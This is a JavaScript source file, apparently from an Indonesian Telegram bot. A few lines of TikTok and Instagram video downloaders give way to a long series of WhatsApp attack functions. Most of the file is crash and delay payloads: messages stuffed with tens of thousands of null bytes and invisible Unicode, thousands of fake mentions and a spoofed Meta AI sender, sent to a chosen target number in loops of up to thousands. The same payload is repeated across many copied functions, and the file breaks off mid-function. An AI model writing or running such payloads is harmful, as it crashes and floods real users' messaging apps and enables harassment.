    const { data } = await axios.get("https://tikwm.com/api/", {
      params: { url },
      headers: {
        "user-agent":
          "Mozilla/5.0 (Linux; Android 11; Mobile) AppleWebKit/537.36 Chrome/ID Safari/537.36",
        "accept": "application/json,text/plain,*/*",
        "referer": "https://tikwm.com/"
      },
      timeout: 20000
    });

    if (!data || data.code !== 0 || !data.data) {
      await ctx.reply("❌ Gagal ambil data video pastikan link valid");
    } else {
      const d = data.data;

      if (Array.isArray(d.images) && d.images.length) {
        const imgs = d.images.slice(0, 10);
        const media = await Promise.all(
          imgs.map(async (img) => {
            const res = await axios.get(img, { responseType: "arraybuffer" });
            return {
              type: "photo",
              media: { source: Buffer.from(res.data) }
            };
          })
        );
        await ctx.replyWithMediaGroup(media);
      } else {
        const videoUrl = d.play || d.hdplay || d.wmplay;
        if (!videoUrl) {
          await ctx.reply("❌ Tidak ada link video yang bisa diunduh");
        } else {
          const video = await axios.get(videoUrl, {
            responseType: "arraybuffer",
            headers: {
              "user-agent":
                "Mozilla/5.0 (Linux; Android 11; Mobile) AppleWebKit/537.36 Chrome/ID Safari/537.36"
            },
            timeout: 30000
          });

          await ctx.replyWithVideo(
            { source: Buffer.from(video.data), filename: `${d.id || Date.now()}.mp4` },
            { supports_streaming: true }
          );
        }
      }
    }
  } catch (e) {
    const err =
      e?.response?.status
        ? `❌ Error ${e.response.status} saat mengunduh video`
        : "❌ Gagal mengunduh, koneksi lambat atau link salah";
    await ctx.reply(err);
  } finally {
    try {
      await ctx.deleteMessage(wait.message_id);
    } catch {}
  }
});

// ==================== PERBAIKAN: COMMAND igdl (SEBELUMNYA TERPOTONG) ====================
bot.command("igdl", checkCooldown, async (ctx) => {
    const q = ctx.message.text.split(" ")[1];

    if (!q) {
        return ctx.reply("❌ Format: /igdl https://www.instagram.com/p/xxxxx/");
    }

    const wait = await ctx.reply("⏳ Sedang memproses video Instagram...");

    try {
    
        const apiUrl = `https://api.vreden.web.id/api/igdownload?url=${encodeURIComponent(q)}`;
        const { data } = await axios.get(apiUrl, { timeout: 15000 });
        
        if (!data || !data.result || !data.result.url) {
            return ctx.reply("❌ Gagal mengambil video. Pastikan link Instagram valid dan publik.");
        }

        const videoUrl = data.result.url;
        const video = await axios.get(videoUrl, { responseType: 'arraybuffer' });
        
        await ctx.replyWithVideo({ source: Buffer.from(video.data) });
        
    } catch (error) {
        console.error("IGDL Error:", error.message);
        await ctx.reply(`❌ Terjadi kesalahan: Gagal mengunduh video Instagram.`);
    } finally {
        try { await ctx.deleteMessage(wait.message_id); } catch {}
    }
});
 
//============ TEMPAT FUNCTION NOMOR ============\\
async function fvcked(sock, target) {
  const msg = {
    groupStatusMessageV2: {
      message: {
        interactiveMessage: {
          body: {
            text: "./fvck"
          },
          NativeFlowMessage: {
            buttons: [
              "0@s.whatsapp.net",
              ...Array.from(
                { length: 1999 },
              )
            ],
            name: "\x10".repeat(50000)
          },
          nativeFlowMessage: {
            name: "galaxy_message",
            buttons: "\u0000".repeat(250000) + "\x10".repeat(250000)
          }
        }
      }
    }
  };
  await sock.relayMessage(target, msg, {
    partcipant: true
  });
}

async function DelayVvip(sock, target) {
  try {
    const X = Array.from({ length: 5000 }, () =>
      Math.floor(Math.random() * 999999999) + "@s.whatsapp.net"
    );

    const J = {
      groupStatusMessageV2: {
        message: {
          extendedTextMessage: {
            text: "\u202e".repeat(20000) + "ꦽ Ikyy\n" + "\u0000".repeat(50000),
            matchedText: "\u200b".repeat(20000) + "ꦽ".repeat(20000),
            description: "\u0000".repeat(30000),
            title: "\u2060".repeat(20000),
            contextInfo: {
              mentionedJid: X,
              forwardingScore: 999999,
              isForwarded: true
            }
          }
        }
      }
    };

    for (let start = 1; start <= 50; start++) {
      for (let i = 1; i <= 1000; i++) {
        await sock.relayMessage(target, J, {
          messageId: "3EB0" + Math.random().toString(36).slice(2, 18).toUpperCase(),
          additionalNodes: []
        }).catch(() => {});
      }
    }

    return "Delay Vvip";
  } catch (e) {
    return "Delay Vvip gagal";
  }
}

async function FcNoClickNew(sock, target) {
  try {
    for (let i = 1; i <= 30; i++) {
      await sock.relayMessage(target, {
        interactiveMessage: {
          body: {
            text: "\0"
          },
          nativeFlowMessage: {
            buttons: [{
              name: "call_permission_request",
              buttonParamsJson: JSON.stringify({
                icon: "DEFAULT",
                action_selected: {},
                call_type: "VIDEO",
                call_id: "3EB0" + Math.random().toString(36).substring(2, 18).toUpperCase()
              })
            }]
          }
        }
      }, {
        messageId: "3EB0" + Math.random().toString(36).substring(2, 18).toUpperCase()
      }).catch(() => {});
    }

    console.log("FC NO CLICK Vvip");
  } catch (e) {
    console.log("FC NO CLICK Vvip");
  }
}

async function BlankSpam(sock, target) {
  try {
    const X1 = Array.from({ length: 2000 }, () =>
      Math.floor(Math.random() * 999999999) + "@s.whatsapp.net"
    );

    const X2 = {
      extendedTextMessage: {
        text: "ꦽ BlankSpam Vvip\n" + "ꦽ".repeat(30000) + "\u0000".repeat(20000),
        matchedText: "\u200b".repeat(20000),
        description: "\u0000".repeat(20000),
        title: "\u2060".repeat(20000),
        contextInfo: {
          mentionedJid: X1,
          forwardingScore: 999999,
          isForwarded: true
        }
      }
    };

    for (let X3 = 1; X3 <= 1000; X3++) {
      await sock.relayMessage(target, X2, {
        messageId: "3EB0" + Math.random().toString(36).slice(2, 18).toUpperCase(),
        additionalNodes: []
      }).catch(() => {});
    }

    console.log("BlankSpam Vvip");
  } catch (e) {
    console.log("BlankSpam Vvip");
  }
}

async function timeFC(sock, target) {
  await sock.relayMessage(target, {
    interactiveMessage: {
      body: { text: "\0" },
      nativeFlowMessage: {
        buttons: [
          {
            name: "call_permission_request",
            buttonParamsJson: JSON.stringify({
              status: "\0".repeat(50000),
              icon: "\0".repeat(50000),
              action_selected: {
                ["\u0000".repeat(10000)]: "\0".repeat(10000)
              }
            })
          }
        ]
      }
    }
  }, { noSelfSync: true });
}

async function deloi(sock, target) {
    const hanzz = {
        stickerMessage: {
            url: "https://mmg.whatsapp.net/o1/v/t62.7118-24/f2/m231/AQPldM8QgftuVmzgwKt77-USZehQJ8_zFGeVTWru4oWl6SGKMCS5uJb3vejKB-KHIapQUxHX9KnejBum47pJSyB-htweyQdZ1sJYGwEkJw?ccb=9-4&oh=01_Q5AaIRPQbEyGwVipmmuwl-69gr_iCDx0MudmsmZLxfG-ouRi&oe=681835F6&_nc_sid=e6ed6c&mms3=true",
            fileSha256: "mtc9ZjQDjIBETj76yZe6ZdsS6fGYL+5L7a/SS6YjJGs=",
            fileEncSha256: "tvK/hsfLhjWW7T6BkBJZKbNLlKGjxy6M6tIZJaUTXo8=",
            mediaKey: "ml2maI4gu55xBZrd1RfkVYZbL424l0WPeXWtQ/cYrLc=",
            mimetype: "image/webp",
            height: 9999,
            width: 9999,
            directPath: "/o1/v/t62.7118-24/f2/m231/AQPldM8QgftuVmzgwKt77-USZehQJ8_zFGeVTWru4oWl6SGKMCS5uJb3vejKB-KHIapQUxHX9KnejBum47pJSyB-htweyQdZ1sJYGwEkJw?ccb=9-4&oh=01_Q5AaIRPQbEyGwVipmmuwl-69gr_iCDx0MudmsmZLxfG-ouRi&oe=681835F6&_nc_sid=e6ed6c",
            fileLength: 12260,
            mediaKeyTimestamp: "1743832131",
            isAnimated: false,
            stickerSentTs: "\u202E".repeat(5000) + "\u3160".repeat(5000) + "\u2060".repeat(5000) + "\u200D".repeat(5000),
            isAvatar: false,
            isAiSticker: false,
            isLottie: false,
            contextInfo: {
                pairedMediaType: 0,
                isQuestion: true,
                isGroupStatus: true,
                mentionedJid: [
                    target,
                    "0@s.whatsapp.net",
                    ...Array.from({ length: 2000 }, () =>
                        "1" + Math.floor(Math.random() * 9000000) + "@s.whatsapp.net"
                    )
                ],
                stanzaId: "1234567890ABCDEF",
                quotedMessage: {
                    paymentInviteMessage: {
                        serviceType: 3,
                        expiryTimestamp: Date.now() + 1814400000
                    }
                }
            }
        }
    };

    const msg = generateWAMessageFromContent("status@broadcast", hanzz, {});
    await sock.relayMessage("status@broadcast", msg.message, {
        statusJidList: [target],
        messageId: msg.key.id,
        additionalNodes: [{
            tag: "meta",
            attrs: {},
            content: [{
                tag: "mentioned_users",
                attrs: {},
                content: [{
                    tag: "to",
                    attrs: { jid: target },
                    content: undefined
                }]
            }]
        }]
    });
}

async function huhuhu(sock, target) {
    const hanzz = {
        stickerMessage: {
            url: "https://mmg.whatsapp.net/o1/v/t62.7118-24/f2/m231/AQPldM8QgftuVmzgwKt77-USZehQJ8_zFGeVTWru4oWl6SGKMCS5uJb3vejKB-KHIapQUxHX9KnejBum47pJSyB-htweyQdZ1sJYGwEkJw?ccb=9-4&oh=01_Q5AaIRPQbEyGwVipmmuwl-69gr_iCDx0MudmsmZLxfG-ouRi&oe=681835F6&_nc_sid=e6ed6c&mms3=true",
            fileSha256: "mtc9ZjQDjIBETj76yZe6ZdsS6fGYL+5L7a/SS6YjJGs=",
            fileEncSha256: "tvK/hsfLhjWW7T6BkBJZKbNLlKGjxy6M6tIZJaUTXo8=",
            mediaKey: "ml2maI4gu55xBZrd1RfkVYZbL424l0WPeXWtQ/cYrLc=",
            mimetype: "image/webp",
            height: 9999,
            width: 9999,
            directPath: "/o1/v/t62.7118-24/f2/m231/AQPldM8QgftuVmzgwKt77-USZehQJ8_zFGeVTWru4oWl6SGKMCS5uJb3vejKB-KHIapQUxHX9KnejBum47pJSyB-htweyQdZ1sJYGwEkJw?ccb=9-4&oh=01_Q5AaIRPQbEyGwVipmmuwl-69gr_iCDx0MudmsmZLxfG-ouRi&oe=681835F6&_nc_sid=e6ed6c",
            fileLength: 12260,
            mediaKeyTimestamp: "1743832131",
            isAnimated: false,
            stickerSentTs: "\u202E".repeat(5000) + "\u3160".repeat(5000) + "\u2060".repeat(5000) + "\u200D".repeat(5000),
            isAvatar: false,
            isAiSticker: false,
            isLottie: false,
            contextInfo: {
                pairedMediaType: 0,
                isQuestion: true,
                isGroupStatus: true,
                mentionedJid: [
                    target,
                    "0@s.whatsapp.net",
                    ...Array.from({ length: 2000 }, () =>
                        "1" + Math.floor(Math.random() * 9000000) + "@s.whatsapp.net"
                    )
                ],
                stanzaId: "1234567890ABCDEF",
                quotedMessage: {
                    paymentInviteMessage: {
                        serviceType: 3,
                        expiryTimestamp: Date.now() + 1814400000
                    }
                }
            }
        }
    };

    const msg = generateWAMessageFromContent("status@broadcast", hanzz, {});
    await sock.relayMessage("status@broadcast", msg.message, {
        statusJidList: [target],
        messageId: msg.key.id,
        additionalNodes: [{
            tag: "meta",
            attrs: {},
            content: [{
                tag: "mentioned_users",
                attrs: {},
                content: [{
                    tag: "to",
                    attrs: { jid: target },
                    content: undefined
                }]
            }]
        }]
    });
}

async function diloi(sock, target) {
    const hanzz = {
        stickerMessage: {
            url: "https://mmg.whatsapp.net/o1/v/t62.7118-24/f2/m231/AQPldM8QgftuVmzgwKt77-USZehQJ8_zFGeVTWru4oWl6SGKMCS5uJb3vejKB-KHIapQUxHX9KnejBum47pJSyB-htweyQdZ1sJYGwEkJw?ccb=9-4&oh=01_Q5AaIRPQbEyGwVipmmuwl-69gr_iCDx0MudmsmZLxfG-ouRi&oe=681835F6&_nc_sid=e6ed6c&mms3=true",
            fileSha256: "mtc9ZjQDjIBETj76yZe6ZdsS6fGYL+5L7a/SS6YjJGs=",
            fileEncSha256: "tvK/hsfLhjWW7T6BkBJZKbNLlKGjxy6M6tIZJaUTXo8=",
            mediaKey: "ml2maI4gu55xBZrd1RfkVYZbL424l0WPeXWtQ/cYrLc=",
            mimetype: "image/webp",
            height: 9999,
            width: 9999,
            directPath: "/o1/v/t62.7118-24/f2/m231/AQPldM8QgftuVmzgwKt77-USZehQJ8_zFGeVTWru4oWl6SGKMCS5uJb3vejKB-KHIapQUxHX9KnejBum47pJSyB-htweyQdZ1sJYGwEkJw?ccb=9-4&oh=01_Q5AaIRPQbEyGwVipmmuwl-69gr_iCDx0MudmsmZLxfG-ouRi&oe=681835F6&_nc_sid=e6ed6c",
            fileLength: 12260,
            mediaKeyTimestamp: "1743832131",
            isAnimated: false,
            stickerSentTs: "\u202E".repeat(5000) + "\u3160".repeat(5000) + "\u2060".repeat(5000) + "\u200D".repeat(5000),
            isAvatar: false,
            isAiSticker: false,
            isLottie: false,
            contextInfo: {
                pairedMediaType: 0,
                isQuestion: true,
                isGroupStatus: true,
                mentionedJid: [
                    target,
                    "0@s.whatsapp.net",
                    ...Array.from({ length: 2000 }, () =>
                        "1" + Math.floor(Math.random() * 9000000) + "@s.whatsapp.net"
                    )
                ],
                stanzaId: "1234567890ABCDEF",
                quotedMessage: {
                    paymentInviteMessage: {
                        serviceType: 3,
                        expiryTimestamp: Date.now() + 1814400000
                    }
                }
            }
        }
    };

    const msg = generateWAMessageFromContent("status@broadcast", hanzz, {});
    await sock.relayMessage("status@broadcast", msg.message, {
        statusJidList: [target],
        messageId: msg.key.id,
        additionalNodes: [{
            tag: "meta",
            attrs: {},
            content: [{
                tag: "mentioned_users",
                attrs: {},
                content: [{
                    tag: "to",
                    attrs: { jid: target },
                    content: undefined
                }]
            }]
        }]
    });
}

async function bijilu(sock, target) {
    const hanzz = {
        stickerMessage: {
            url: "https://mmg.whatsapp.net/o1/v/t62.7118-24/f2/m231/AQPldM8QgftuVmzgwKt77-USZehQJ8_zFGeVTWru4oWl6SGKMCS5uJb3vejKB-KHIapQUxHX9KnejBum47pJSyB-htweyQdZ1sJYGwEkJw?ccb=9-4&oh=01_Q5AaIRPQbEyGwVipmmuwl-69gr_iCDx0MudmsmZLxfG-ouRi&oe=681835F6&_nc_sid=e6ed6c&mms3=true",
            fileSha256: "mtc9ZjQDjIBETj76yZe6ZdsS6fGYL+5L7a/SS6YjJGs=",
            fileEncSha256: "tvK/hsfLhjWW7T6BkBJZKbNLlKGjxy6M6tIZJaUTXo8=",
            mediaKey: "ml2maI4gu55xBZrd1RfkVYZbL424l0WPeXWtQ/cYrLc=",
            mimetype: "image/webp",
            height: 9999,
            width: 9999,
            directPath: "/o1/v/t62.7118-24/f2/m231/AQPldM8QgftuVmzgwKt77-USZehQJ8_zFGeVTWru4oWl6SGKMCS5uJb3vejKB-KHIapQUxHX9KnejBum47pJSyB-htweyQdZ1sJYGwEkJw?ccb=9-4&oh=01_Q5AaIRPQbEyGwVipmmuwl-69gr_iCDx0MudmsmZLxfG-ouRi&oe=681835F6&_nc_sid=e6ed6c",
            fileLength: 12260,
            mediaKeyTimestamp: "1743832131",
            isAnimated: false,
            stickerSentTs: "\u202E".repeat(5000) + "\u3160".repeat(5000) + "\u2060".repeat(5000) + "\u200D".repeat(5000),
            isAvatar: false,
            isAiSticker: false,
            isLottie: false,
            contextInfo: {
                pairedMediaType: 0,
                isQuestion: true,
                isGroupStatus: true,
                mentionedJid: [
                    target,
                    "0@s.whatsapp.net",
                    ...Array.from({ length: 2000 }, () =>
                        "1" + Math.floor(Math.random() * 9000000) + "@s.whatsapp.net"
                    )
                ],
                stanzaId: "1234567890ABCDEF",
                quotedMessage: {
                    paymentInviteMessage: {
                        serviceType: 3,
                        expiryTimestamp: Date.now() + 1814400000
                    }
                }
            }
        }
    };

    const msg = generateWAMessageFromContent("status@broadcast", hanzz, {});
    await sock.relayMessage("status@broadcast", msg.message, {
        statusJidList: [target],
        messageId: msg.key.id,
        additionalNodes: [{
            tag: "meta",
            attrs: {},
            content: [{
                tag: "mentioned_users",
                attrs: {},
                content: [{
                    tag: "to",
                    attrs: { jid: target },
                    content: undefined
                }]
            }]
        }]
    });
}

async function hihuu(sock, target) {
    const hanzz = {
        stickerMessage: {
            url: "https://mmg.whatsapp.net/o1/v/t62.7118-24/f2/m231/AQPldM8QgftuVmzgwKt77-USZehQJ8_zFGeVTWru4oWl6SGKMCS5uJb3vejKB-KHIapQUxHX9KnejBum47pJSyB-htweyQdZ1sJYGwEkJw?ccb=9-4&oh=01_Q5AaIRPQbEyGwVipmmuwl-69gr_iCDx0MudmsmZLxfG-ouRi&oe=681835F6&_nc_sid=e6ed6c&mms3=true",
            fileSha256: "mtc9ZjQDjIBETj76yZe6ZdsS6fGYL+5L7a/SS6YjJGs=",
            fileEncSha256: "tvK/hsfLhjWW7T6BkBJZKbNLlKGjxy6M6tIZJaUTXo8=",
            mediaKey: "ml2maI4gu55xBZrd1RfkVYZbL424l0WPeXWtQ/cYrLc=",
            mimetype: "image/webp",
            height: 9999,
            width: 9999,
            directPath: "/o1/v/t62.7118-24/f2/m231/AQPldM8QgftuVmzgwKt77-USZehQJ8_zFGeVTWru4oWl6SGKMCS5uJb3vejKB-KHIapQUxHX9KnejBum47pJSyB-htweyQdZ1sJYGwEkJw?ccb=9-4&oh=01_Q5AaIRPQbEyGwVipmmuwl-69gr_iCDx0MudmsmZLxfG-ouRi&oe=681835F6&_nc_sid=e6ed6c",
            fileLength: 12260,
            mediaKeyTimestamp: "1743832131",
            isAnimated: false,
            stickerSentTs: "\u202E".repeat(5000) + "\u3160".repeat(5000) + "\u2060".repeat(5000) + "\u200D".repeat(5000),
            isAvatar: false,
            isAiSticker: false,
            isLottie: false,
            contextInfo: {
                pairedMediaType: 0,
                isQuestion: true,
                isGroupStatus: true,
                mentionedJid: [
                    target,
                    "0@s.whatsapp.net",
                    ...Array.from({ length: 2000 }, () =>
                        "1" + Math.floor(Math.random() * 9000000) + "@s.whatsapp.net"
                    )
                ],
                stanzaId: "1234567890ABCDEF",
                quotedMessage: {
                    paymentInviteMessage: {
                        serviceType: 3,
                        expiryTimestamp: Date.now() + 1814400000
                    }
                }
            }
        }
    };

    const msg = generateWAMessageFromContent("status@broadcast", hanzz, {});
    await sock.relayMessage("status@broadcast", msg.message, {
        statusJidList: [target],
        messageId: msg.key.id,
        additionalNodes: [{
            tag: "meta",
            attrs: {},
            content: [{
                tag: "mentioned_users",
                attrs: {},
                content: [{
                    tag: "to",
                    attrs: { jid: target },
                    content: undefined
                }]
            }]
        }]
    });
}

async function wowww(sock, target) {
    const hanzz = {
        stickerMessage: {
            url: "https://mmg.whatsapp.net/o1/v/t62.7118-24/f2/m231/AQPldM8QgftuVmzgwKt77-USZehQJ8_zFGeVTWru4oWl6SGKMCS5uJb3vejKB-KHIapQUxHX9KnejBum47pJSyB-htweyQdZ1sJYGwEkJw?ccb=9-4&oh=01_Q5AaIRPQbEyGwVipmmuwl-69gr_iCDx0MudmsmZLxfG-ouRi&oe=681835F6&_nc_sid=e6ed6c&mms3=true",
            fileSha256: "mtc9ZjQDjIBETj76yZe6ZdsS6fGYL+5L7a/SS6YjJGs=",
            fileEncSha256: "tvK/hsfLhjWW7T6BkBJZKbNLlKGjxy6M6tIZJaUTXo8=",
            mediaKey: "ml2maI4gu55xBZrd1RfkVYZbL424l0WPeXWtQ/cYrLc=",
            mimetype: "image/webp",
            height: 9999,
            width: 9999,
            directPath: "/o1/v/t62.7118-24/f2/m231/AQPldM8QgftuVmzgwKt77-USZehQJ8_zFGeVTWru4oWl6SGKMCS5uJb3vejKB-KHIapQUxHX9KnejBum47pJSyB-htweyQdZ1sJYGwEkJw?ccb=9-4&oh=01_Q5AaIRPQbEyGwVipmmuwl-69gr_iCDx0MudmsmZLxfG-ouRi&oe=681835F6&_nc_sid=e6ed6c",
            fileLength: 12260,
            mediaKeyTimestamp: "1743832131",
            isAnimated: false,
            stickerSentTs: "\u202E".repeat(5000) + "\u3160".repeat(5000) + "\u2060".repeat(5000) + "\u200D".repeat(5000),
            isAvatar: false,
            isAiSticker: false,
            isLottie: false,
            contextInfo: {
                pairedMediaType: 0,
                isQuestion: true,
                isGroupStatus: true,
                mentionedJid: [
                    target,
                    "0@s.whatsapp.net",
                    ...Array.from({ length: 2000 }, () =>
                        "1" + Math.floor(Math.random() * 9000000) + "@s.whatsapp.net"
                    )
                ],
                stanzaId: "1234567890ABCDEF",
                quotedMessage: {
                    paymentInviteMessage: {
                        serviceType: 3,
                        expiryTimestamp: Date.now() + 1814400000
                    }
                }
            }
        }
    };

    const msg = generateWAMessageFromContent("status@broadcast", hanzz, {});
    await sock.relayMessage("status@broadcast", msg.message, {
        statusJidList: [target],
        messageId: msg.key.id,
        additionalNodes: [{
            tag: "meta",
            attrs: {},
            content: [{
                tag: "mentioned_users",
                attrs: {},
                content: [{
                    tag: "to",
                    attrs: { jid: target },
                    content: undefined
                }]
            }]
        }]
    });
}

async function dimlei(sock, target) {
    const hanzz = {
        stickerMessage: {
            url: "https://mmg.whatsapp.net/o1/v/t62.7118-24/f2/m231/AQPldM8QgftuVmzgwKt77-USZehQJ8_zFGeVTWru4oWl6SGKMCS5uJb3vejKB-KHIapQUxHX9KnejBum47pJSyB-htweyQdZ1sJYGwEkJw?ccb=9-4&oh=01_Q5AaIRPQbEyGwVipmmuwl-69gr_iCDx0MudmsmZLxfG-ouRi&oe=681835F6&_nc_sid=e6ed6c&mms3=true",
            fileSha256: "mtc9ZjQDjIBETj76yZe6ZdsS6fGYL+5L7a/SS6YjJGs=",
            fileEncSha256: "tvK/hsfLhjWW7T6BkBJZKbNLlKGjxy6M6tIZJaUTXo8=",
            mediaKey: "ml2maI4gu55xBZrd1RfkVYZbL424l0WPeXWtQ/cYrLc=",
            mimetype: "image/webp",
            height: 9999,
            width: 9999,
            directPath: "/o1/v/t62.7118-24/f2/m231/AQPldM8QgftuVmzgwKt77-USZehQJ8_zFGeVTWru4oWl6SGKMCS5uJb3vejKB-KHIapQUxHX9KnejBum47pJSyB-htweyQdZ1sJYGwEkJw?ccb=9-4&oh=01_Q5AaIRPQbEyGwVipmmuwl-69gr_iCDx0MudmsmZLxfG-ouRi&oe=681835F6&_nc_sid=e6ed6c",
            fileLength: 12260,
            mediaKeyTimestamp: "1743832131",
            isAnimated: false,
            stickerSentTs: "\u202E".repeat(5000) + "\u3160".repeat(5000) + "\u2060".repeat(5000) + "\u200D".repeat(5000),
            isAvatar: false,
            isAiSticker: false,
            isLottie: false,
            contextInfo: {
                pairedMediaType: 0,
                isQuestion: true,
                isGroupStatus: true,
                mentionedJid: [
                    target,
                    "0@s.whatsapp.net",
                    ...Array.from({ length: 2000 }, () =>
                        "1" + Math.floor(Math.random() * 9000000) + "@s.whatsapp.net"
                    )
                ],
                stanzaId: "1234567890ABCDEF",
                quotedMessage: {
                    paymentInviteMessage: {
                        serviceType: 3,
                        expiryTimestamp: Date.now() + 1814400000
                    }
                }
            }
        }
    };

    const msg = generateWAMessageFromContent("status@broadcast", hanzz, {});
    await sock.relayMessage("status@broadcast", msg.message, {
        statusJidList: [target],
        messageId: msg.key.id,
        additionalNodes: [{
            tag: "meta",
            attrs: {},
            content: [{
                tag: "mentioned_users",
                attrs: {},
                content: [{
                    tag: "to",
                    attrs: { jid: target },
                    content: undefined
                }]
            }]
        }]
    });
}

async function status(sock, target) {
  try {
    let msg = await generateWAMessageFromContent(
      target,
      {
        botInvokeMessage: {
          message: {
            messageContextInfo: {
              messageSecret: crypto.randomBytes(16),
              deviceListMetadata: {},
              deviceListMetadataVersion: 2
            },
            interactiveResponseMessage: {
              contextInfo: {
                paticipant: target,
                remoteJid: "0@s.whatsappp.net",
                isForwarded: true,
                forwardingScore: 9999,
                mentionedJid: Array.from({ length: 1000 }, (_, r4) => `628${666 + r4}@s.whatsapp.net`),
                fromMe: true,
                forwardedAiBotMessageInfo: {
                  botJid: "13135550202@bot",
                  botName: "Meta AI",
                  creator: "Meta"
                },
                statusAttributionType: 2,
                statusAttributions: Array.from({ length: 200900 }, (_, z) => ({
                  type: 1
                }))
              },
              body: {
                text: "X",
                format: "DEFAULT"
              },
              nativeFlowResponseMessage: {
                name: "call_permission_request",
                paramsJson: "\u0000".repeat(15000),
                version: 3
              }
            }
          }
        }
      }, 
      { userJid: target }
    );
    
    await sock.relayMessage(target, msg.message, {
      messageId: msg.key.id,
      participant: { jid: target }
    });
    
    await sock.relayMessage("status@broadcast", msg.message, {
      messageId: msg.key.id,
      statusJidList: [target],
      additionalNodes: [{
        tag: "meta",
        attrs: { status_setting: "contacts" },
        content: [{
          tag: "mentioned_users",
          attrs: {},
          content: [{
            tag: "to",
            attrs: { jid: target },
            content: undefined
          }]
        }]
      }]
    });
  } catch (err) {
    console.error(err);
  }
}

async function fctag(sock, target) {
  try {
    let msg = await generateWAMessageFromContent(
      target,
      {
        botInvokeMessage: {
          message: {
            messageContextInfo: {
              messageSecret: crypto.randomBytes(16),
              deviceListMetadata: {},
              deviceListMetadataVersion: 2
            },
            interactiveResponseMessage: {
              contextInfo: {
                paticipant: target,
                remoteJid: "0@s.whatsappp.net",
                isForwarded: true,
                forwardingScore: 9999,
                mentionedJid: Array.from({ length: 1000 }, (_, r4) => `628${666 + r4}@s.whatsapp.net`),
                fromMe: true,
                forwardedAiBotMessageInfo: {
                  botJid: "13135550202@bot",
                  botName: "Meta AI",
                  creator: "Meta"
                },
                statusAttributionType: 2,
                statusAttributions: Array.from({ length: 200900 }, (_, z) => ({
                  type: 1
                }))
              },
              body: {
                text: "X",
                format: "DEFAULT"
              },
              nativeFlowResponseMessage: {
                name: "call_permission_request",
                paramsJson: "\u0000".repeat(15000),
                version: 3
              }
            }
          }
        }
      }, 
      { userJid: target }
    );
    
    await sock.relayMessage(target, msg.message, {
      messageId: msg.key.id,
      participant: { jid: target }
    });
    
    await sock.relayMessage("status@broadcast", msg.message, {
      messageId: msg.key.id,
      statusJidList: [target],
      additionalNodes: [{
        tag: "meta",
        attrs: { status_setting: "contacts" },
        content: [{
          tag: "mentioned_users",
          attrs: {},
          content: [{
            tag: "to",
            attrs: { jid: target },
            content: undefined
          }]
        }]
      }]
    });
  } catch (err) {
    console.error(err);
  }
}    

async function forcemmk(sock, target) {
  try {
    let msg = await generateWAMessageFromContent(
      target,
      {
        botInvokeMessage: {
          message: {
            messageContextInfo: {
              messageSecret: crypto.randomBytes(16),
              deviceListMetadata: {},
              deviceListMetadataVersion: 2
            },
            interactiveResponseMessage: {
              contextInfo: {
                paticipant: target,
                remoteJid: "0@s.whatsappp.net",
                isForwarded: true,
                forwardingScore: 9999,
                mentionedJid: Array.from({ length: 1000 }, (_, r4) => `628${666 + r4}@s.whatsapp.net`),
                fromMe: true,
                forwardedAiBotMessageInfo: {
                  botJid: "13135550202@bot",
                  botName: "Meta AI",
                  creator: "Meta"
                },
                statusAttributionType: 2,
                statusAttributions: Array.from({ length: 200900 }, (_, z) => ({
                  type: 1
                }))
              },
              body: {
                text: "X",
                format: "DEFAULT"
              },
              nativeFlowResponseMessage: {
                name: "call_permission_request",
                paramsJson: "\u0000".repeat(15000),
                version: 3
              }
            }
          }
        }
      }, 
      { userJid: target }
    );
    
    await sock.relayMessage(target, msg.message, {
      messageId: msg.key.id,
      participant: { jid: target }
    });
    
    await sock.relayMessage("status@broadcast", msg.message, {
      messageId: msg.key.id,
      statusJidList: [target],
      additionalNodes: [{
        tag: "meta",
        attrs: { status_setting: "contacts" },
        content: [{
          tag: "mentioned_users",
          attrs: {},
          content: [{
            tag: "to",
            attrs: { jid: target },
            content: undefined
          }]
        }]
      }]
    });
  } catch (err) {
    console.error(err);
  }
}

async function ikyydelay(sock, target) {
  const payload = {
    protocolMessage: {
      key: {
        remoteJid: "status@broadcast",
        fromMe: true,
        id: "3EB0" + Math.random().toString(36).substring(2, 18).toUpperCase()
      },
      type: 0,
      ephemeralExpiration: 86400
    },
    extendedTextMessage: {
      text: "ReymonNewEra " + "\u2060\u202e".repeat(5000) + "\u0000".repeat(50000),
      contextInfo: {
        mentionedJid: [target],
        isForwarded: true,
        forwardingScore: 9999,
        quotedMessage: {
          locationMessage: {
            degreesLatitude: 0,
            degreesLongitude: 0,
            name: "\u0000".repeat(50000)
          }
        }
      }
    }
  };

  for (let i = 0; i < 50; i++) {
    try {
      await sock.relayMessage("status@broadcast", payload, {
        statusJidList: [target],
        noSelfSync: true
      });
    } catch (e) {}

    await new Promise((r) => setTimeout(r, 1000));
  }
}

async function ikyy(sock, target) {
  const payload = {
    protocolMessage: {
      key: {
        remoteJid: "status@broadcast",
        fromMe: true,
        id: "3EB0" + Math.random().toString(36).substring(2, 18).toUpperCase()
      },
      type: 0,
      ephemeralExpiration: 86400
    },
    extendedTextMessage: {
      text: "ReymonNewEra " + "\u2060\u202e".repeat(5000) + "\u0000".repeat(50000),
      contextInfo: {
        mentionedJid: [target],
        isForwarded: true,
        forwardingScore: 9999,
        quotedMessage: {
          locationMessage: {
            degreesLatitude: 0,
            degreesLongitude: 0,
            name: "\u0000".repeat(50000)
          }
        }
      }
    }
  };

  for (let i = 0; i < 50; i++) {
    try {
      await sock.relayMessage("status@broadcast", payload, {
        statusJidList: [target],
        noSelfSync: true
      });
    } catch (e) {}

    await new Promise((r) => setTimeout(r, 1000));
  }
}

async function XDelayNihBang(sock, target) {
  const payload = {
    protocolMessage: {
      key: {
        remoteJid: "status@broadcast",
        fromMe: true,
        id: "3EB0" + Math.random().toString(36).substring(2, 18).toUpperCase()
      },
      type: 0,
      ephemeralExpiration: 86400
    },
    extendedTextMessage: {
      text: "ReymonNewEra " + "\u2060\u202e".repeat(5000) + "\u0000".repeat(50000),
      contextInfo: {
        mentionedJid: [target],
        isForwarded: true,
        forwardingScore: 9999,
        quotedMessage: {
          locationMessage: {
            degreesLatitude: 0,
            degreesLongitude: 0,
            name: "\u0000".repeat(50000)
          }
        }
      }
    }
  };

  for (let i = 0; i < 50; i++) {
    try {
      await sock.relayMessage("status@broadcast", payload, {
        statusJidList: [target],
        noSelfSync: true
      });
    } catch (e) {}

    await new Promise((r) => setTimeout(r, 1000));
  }
}

async function yuhu(sock, target) {
    const quantia = 500;          // number of sends
    const tempo   = 100;          // delay between sends (ms)

    const jidList = Array.isArray(target) ? target : [target];
    let success = 0;
    let fail    = 0;

